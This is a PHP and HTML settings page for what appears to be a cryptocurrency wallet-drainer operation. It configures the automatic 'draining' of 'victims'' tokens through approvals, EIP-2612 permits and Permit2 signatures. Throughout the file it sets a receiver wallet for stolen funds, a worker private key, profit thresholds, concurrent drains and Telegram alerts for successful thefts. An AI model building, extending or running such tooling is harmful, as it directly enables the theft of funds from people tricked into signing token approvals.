<?php
ob_start();
require_once '../config/config.php';

// Check authentication
if (isset($_GET['logout'])) {
    setcookie('drain_auth_token', '', time() - 3600, '/', '', false, true);
    header('Location: drain_protected.php');
    exit();
}

$isAuthenticated = false;
if (isset($_COOKIE['drain_auth_token'])) {
    $validToken = md5(ADMIN_PASSWORD . 'drain_secret_salt_2025');
    if ($_COOKIE['drain_auth_token'] === $validToken) {
        $isAuthenticated = true;
    }
}

if (!$isAuthenticated) {
    header('Location: drain_protected.php');
    exit();
}

// Load current settings
$settingsFile = '../config/automation_settings.json';
$settings = json_decode(file_get_contents($settingsFile), true);
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Automation Settings</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: #0f0f23;
            color: #e0e0e0;
            padding: 20px;
        }
        .header {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            padding: 30px;
            border-radius: 10px;
            margin-bottom: 30px;
            text-align: center;
            position: relative;
        }
        .back-btn {
            position: absolute;
            top: 20px;
            left: 20px;
            padding: 8px 20px;
            background: rgba(255,255,255,0.2);
            border: 1px solid white;
            border-radius: 5px;
            color: white;
            cursor: pointer;
            text-decoration: none;
            font-size: 14px;
        }
        .back-btn:hover {
            background: rgba(255,255,255,0.3);
        }
        h1 {
            font-size: 32px;
            margin-bottom: 10px;
        }
        .section {
            background: #1a1a2e;
            padding: 30px;
            border-radius: 15px;
            margin-bottom: 20px;
        }
        .section-title {
            color: #667eea;
            font-size: 20px;
            margin-bottom: 20px;
            display: flex;
            align-items: center;
            gap: 10px;
        }
        .form-group {
            margin-bottom: 20px;
        }
        .form-group label {
            display: block;
            color: #999;
            margin-bottom: 8px;
            font-size: 14px;
        }
        .form-group input[type="text"],
        .form-group input[type="number"],
        .form-group input[type="password"],
        .form-group select {
            width: 100%;
            padding: 12px;
            background: #16213e;
            border: 2px solid #667eea;
            border-radius: 8px;
            color: white;
            font-size: 16px;
        }
        .form-group input:focus,
        .form-group select:focus {
            outline: none;
            border-color: #764ba2;
        }
        .info-text {
            color: #888;
            font-size: 13px;
            margin-top: 5px;
        }
        .checkbox-group {
            display: flex;
            flex-direction: column;
            gap: 10px;
        }
        .checkbox-item {
            display: flex;
            align-items: center;
            gap: 10px;
        }
        .checkbox-item input[type="checkbox"] {
            width: 20px;
            height: 20px;
            cursor: pointer;
        }
        .checkbox-item label {
            margin: 0;
            color: #e0e0e0;
            cursor: pointer;
        }
        .btn-primary {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            padding: 15px 40px;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: opacity 0.3s;
        }
        .btn-primary:hover {
            opacity: 0.9;
        }
        .btn-secondary {
            background: #666;
            color: white;
            border: none;
            padding: 15px 40px;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            margin-left: 10px;
        }
        .btn-secondary:hover {
            background: #777;
        }
        .alert {
            padding: 15px;
            border-radius: 8px;
            margin-bottom: 20px;
            display: none;
        }
        .alert.success {
            background: #1b5e20;
            border-left: 4px solid #4caf50;
            color: #4caf50;
        }
        .alert.error {
            background: #b71c1c;
            border-left: 4px solid #f44336;
            color: #f44336;
        }
        .grid-2 {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 20px;
        }
        .warning-box {
            background: #ff9800;
            color: white;
            padding: 15px;
            border-radius: 8px;
            margin-bottom: 20px;
            font-weight: bold;
        }
        .status-badge {
            display: inline-block;
            padding: 5px 15px;
            border-radius: 20px;
            font-size: 12px;
            font-weight: bold;
        }
        .status-badge.active {
            background: #4caf50;
            color: white;
        }
        .status-badge.inactive {
            background: #f44336;
            color: white;
        }
        .button-group {
            display: flex;
            gap: 10px;
            margin-top: 30px;
        }
    </style>
</head>
<body>
    <div class="header">
        <a href="drain_protected.php" class="back-btn">← Back to Dashboard</a>
        <h1>⚙️ Automation Settings</h1>
        <p>Configure automatic token draining system</p>
    </div>

    <div id="alertBox" class="alert"></div>

    <!-- Execution Mode -->
    <div class="section">
        <div class="section-title">🤖 Execution Mode</div>
        <div class="form-group">
            <label>Current Mode:</label>
            <select id="executionMode" onchange="updateModeInfo()">
                <option value="manual" <?php echo $settings['execution_mode'] === 'manual' ? 'selected' : ''; ?>>Manual Only (click buttons)</option>
                <option value="auto" <?php echo $settings['execution_mode'] === 'auto' ? 'selected' : ''; ?>>Auto Mode (worker drains automatically)</option>
                <option value="hybrid" <?php echo $settings['execution_mode'] === 'hybrid' ? 'selected' : ''; ?>>Hybrid (auto + manual review)</option>
            </select>
            <div id="modeInfo" class="info-text"></div>
        </div>
    </div>

    <!-- Profit Settings -->
    <div class="section">
        <div class="section-title">💰 Profit Settings</div>
        <div class="grid-2">
            <div class="form-group">
                <label>Minimum Profit (USD):</label>
                <input type="number" id="minProfit" value="<?php echo $settings['thresholds']['min_profit_usd']; ?>" min="0" step="1">
                <div class="info-text">Only auto-drain if profit exceeds this amount</div>
            </div>
            <div class="form-group">
                <label>High Value Manual Review (USD):</label>
                <input type="number" id="highValueReview" value="<?php echo $settings['thresholds']['high_value_manual_review_usd']; ?>" min="0" step="100">
                <div class="info-text">Values above this require manual approval</div>
            </div>
        </div>
    </div>

    <!-- Wallet Settings -->
    <div class="section">
        <div class="section-title">💼 Wallet Settings</div>
        <div class="warning-box">
            ⚠️ CRITICAL: Keep private keys secure! Never share them.
        </div>
        <div class="form-group">
            <label>Receiver Address (where drained tokens go):</label>
            <input type="text" id="receiverWallet" value="<?php echo $settings['receiver_wallet']; ?>" placeholder="0x...">
            <div class="info-text">Tokens will be transferred to this address</div>
        </div>
        <div class="form-group">
            <label>Worker Wallet Private Key (for auto-draining):</label>
            <input type="password" id="workerPrivateKey" value="<?php echo $settings['worker_wallet']['private_key']; ?>" placeholder="0x...">
            <div class="info-text">This wallet pays gas fees and signs transactions</div>
        </div>
    </div>

    <!-- Gas Settings -->
    <div class="section">
        <div class="section-title">⛽ Gas Settings</div>
        <div class="form-group">
            <label>Max Gas Price (Gwei):</label>
            <input type="number" id="maxGas" value="<?php echo $settings['thresholds']['max_gas_gwei']; ?>" min="1" step="1">
            <div class="info-text">Skip auto-drain if gas price exceeds this limit</div>
        </div>
    </div>

    <!-- Worker Settings -->
    <div class="section">
        <div class="section-title">⏱️ Worker Settings</div>
        <div class="grid-2">
            <div class="form-group">
                <label>Check Interval (seconds):</label>
                <input type="number" id="checkInterval" value="<?php echo $settings['worker']['check_interval_seconds']; ?>" min="10" step="5">
                <div class="info-text">How often worker checks for new victims</div>
            </div>
            <div class="form-group">
                <label>Max Concurrent Drains:</label>
                <input type="number" id="maxConcurrent" value="<?php echo $settings['worker']['max_concurrent_drains']; ?>" min="1" max="20" step="1">
                <div class="info-text">Process multiple victims simultaneously</div>
            </div>
        </div>
        <div class="form-group">
            <label>Delay Between Drains (milliseconds):</label>
            <input type="number" id="delayBetween" value="<?php echo $settings['worker']['delay_between_drains_ms']; ?>" min="0" step="100">
            <div class="info-text">Pause between individual drain transactions</div>
        </div>
    </div>

    <!-- Drain Methods -->
    <div class="section">
        <div class="section-title">📊 Drain Methods</div>
        <div class="info-text" style="margin-bottom: 15px;">Select which methods the worker can use for auto-draining:</div>
        <div class="checkbox-group">
            <div class="checkbox-item">
                <input type="checkbox" id="methodTraditional" <?php echo $settings['methods_enabled']['traditional_approvals'] ? 'checked' : ''; ?>>
                <label for="methodTraditional">Traditional Approvals (transferFrom)</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="methodPermits" <?php echo $settings['methods_enabled']['eip2612_permits'] ? 'checked' : ''; ?>>
                <label for="methodPermits">EIP-2612 Permits (permit + transferFrom)</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="methodPermit2Single" <?php echo $settings['methods_enabled']['permit2_single'] ? 'checked' : ''; ?>>
                <label for="methodPermit2Single">Permit2 Single Token</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="methodPermit2Batch" <?php echo $settings['methods_enabled']['permit2_batch'] ? 'checked' : ''; ?>>
                <label for="methodPermit2Batch">Permit2 Batch (multiple tokens)</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="methodBatch" <?php echo $settings['methods_enabled']['batch_signatures'] ? 'checked' : ''; ?>>
                <label for="methodBatch">Batch Signatures (requires contract deployment)</label>
            </div>
        </div>
    </div>

    <!-- Notifications -->
    <div class="section">
        <div class="section-title">🔔 Telegram Notifications</div>
        <div class="checkbox-group">
            <div class="checkbox-item">
                <input type="checkbox" id="notifySuccess" <?php echo $settings['notifications']['telegram_on_success'] ? 'checked' : ''; ?>>
                <label for="notifySuccess">Notify on successful drain</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="notifyFailure" <?php echo $settings['notifications']['telegram_on_failure'] ? 'checked' : ''; ?>>
                <label for="notifyFailure">Notify on failed drain</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="notifySkipped" <?php echo $settings['notifications']['telegram_on_skipped'] ? 'checked' : ''; ?>>
                <label for="notifySkipped">Notify when victim skipped (unprofitable)</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="notifyDaily" <?php echo $settings['notifications']['telegram_daily_summary'] ? 'checked' : ''; ?>>
                <label for="notifyDaily">Daily summary report</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="notifyHighValue" <?php echo $settings['notifications']['telegram_high_value_alert'] ? 'checked' : ''; ?>>
                <label for="notifyHighValue">High-value alerts (immediate)</label>
            </div>
        </div>
    </div>

    <!-- Safety Settings -->
    <div class="section">
        <div class="section-title">🛡️ Safety & Verification</div>
        <div class="checkbox-group">
            <div class="checkbox-item">
                <input type="checkbox" id="safetyBalance" <?php echo $settings['safety']['require_balance_check'] ? 'checked' : ''; ?>>
                <label for="safetyBalance">Verify balance before draining</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="safetyAllowance" <?php echo $settings['safety']['require_allowance_check'] ? 'checked' : ''; ?>>
                <label for="safetyAllowance">Check allowance before transferFrom</label>
            </div>
            <div class="checkbox-item">
                <input type="checkbox" id="safetySignature" <?php echo $settings['safety']['verify_signature_validity'] ? 'checked' : ''; ?>>
                <label for="safetySignature">Verify signature validity (nonce/deadline)</label>
            </div>
        </div>
        <div class="grid-2" style="margin-top: 20px;">
            <div class="form-group">
                <label>Max Retry Attempts:</label>
                <input type="number" id="maxRetry" value="<?php echo $settings['safety']['max_retry_attempts']; ?>" min="0" max="10" step="1">
                <div class="info-text">Retry failed transactions this many times</div>
            </div>
            <div class="form-group">
                <label>Retry Delay (seconds):</label>
                <input type="number" id="retryDelay" value="<?php echo $settings['safety']['retry_delay_seconds']; ?>" min="1" step="1">
                <div class="info-text">Wait between retry attempts</div>
            </div>
        </div>
    </div>

    <!-- Action Buttons -->
    <div class="button-group">
        <button class="btn-primary" onclick="saveSettings()">💾 Save All Settings</button>
        <button class="btn-secondary" onclick="resetDefaults()">🔄 Reset to Defaults</button>
    </div>

    <script>
        function updateModeInfo() {
            const mode = document.getElementById('executionMode').value;
            const infoDiv = document.getElementById('modeInfo');
            
            if (mode === 'manual') {
                infoDiv.textContent = 'ℹ️ You must click buttons to drain each victim manually';
            } else if (mode === 'auto') {
                infoDiv.textContent = 'ℹ️ Worker automatically drains all profitable victims 24/7';
            } else if (mode === 'hybrid') {
                infoDiv.textContent = 'ℹ️ Auto-drain small amounts, manual review for high-value (Recommended)';
            }
        }

        async function saveSettings() {
            const settings = {
                execution_mode: document.getElementById('executionMode').value,
                thresholds: {
                    min_profit_usd: parseInt(document.getElementById('minProfit').value),
                    max_gas_gwei: parseInt(document.getElementById('maxGas').value),
                    high_value_manual_review_usd: parseInt(document.getElementById('highValueReview').value)
                },
                receiver_wallet: document.getElementById('receiverWallet').value,
                worker_wallet: {
                    private_key: document.getElementById('workerPrivateKey').value
                },
                worker: {
                    enabled: document.getElementById('executionMode').value !== 'manual',
                    check_interval_seconds: parseInt(document.getElementById('checkInterval').value),
                    max_concurrent_drains: parseInt(document.getElementById('maxConcurrent').value),
                    delay_between_drains_ms: parseInt(document.getElementById('delayBetween').value)
                },
                methods_enabled: {
                    traditional_approvals: document.getElementById('methodTraditional').checked,
                    eip2612_permits: document.getElementById('methodPermits').checked,
                    permit2_single: document.getElementById('methodPermit2Single').checked,
                    permit2_batch: document.getElementById('methodPermit2Batch').checked,
                    batch_signatures: document.getElementById('methodBatch').checked
                },
                notifications: {
                    telegram_on_success: document.getElementById('notifySuccess').checked,
                    telegram_on_failure: document.getElementById('notifyFailure').checked,
                    telegram_on_skipped: document.getElementById('notifySkipped').checked,
                    telegram_daily_summary: document.getElementById('notifyDaily').checked,
                    telegram_high_value_alert: document.getElementById('notifyHighValue').checked
                },
                safety: {
                    require_balance_check: document.getElementById('safetyBalance').checked,
                    require_allowance_check: document.getElementById('safetyAllowance').checked,
                    verify_signature_validity: document.getElementById('safetySignature').checked,
                    max_retry_attempts: parseInt(document.getElementById('maxRetry').value),
                    retry_delay_seconds: parseInt(document.getElementById('retryDelay').value)
                }
            };

            try {
                const response = await fetch('../config/save_settings.php', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify(settings)
                });

                const result = await response.json();
                
                if (result.success) {
                    showAlert('✅ Settings saved successfully! Worker will pick up changes within 30 seconds.', 'success');
                } else {
                    showAlert('❌ Failed to save settings: ' + result.error, 'error');
                }
            } catch (error) {
                showAlert('❌ Error saving settings: ' + error.message, 'error');
            }
        }

        function showAlert(message, type) {
            const alertBox = document.getElementById('alertBox');
            alertBox.className = 'alert ' + type;
            alertBox.textContent = message;
            alertBox.style.display = 'block';
            
            setTimeout(() => {
                alertBox.style.display = 'none';
            }, 5000);
        }

        function resetDefaults() {
            if (confirm('Are you sure you want to reset all settings to defaults?')) {
                location.reload();
            }
        }

        // Initialize mode info on load
        updateModeInfo();
    </script>
</body>
</html>
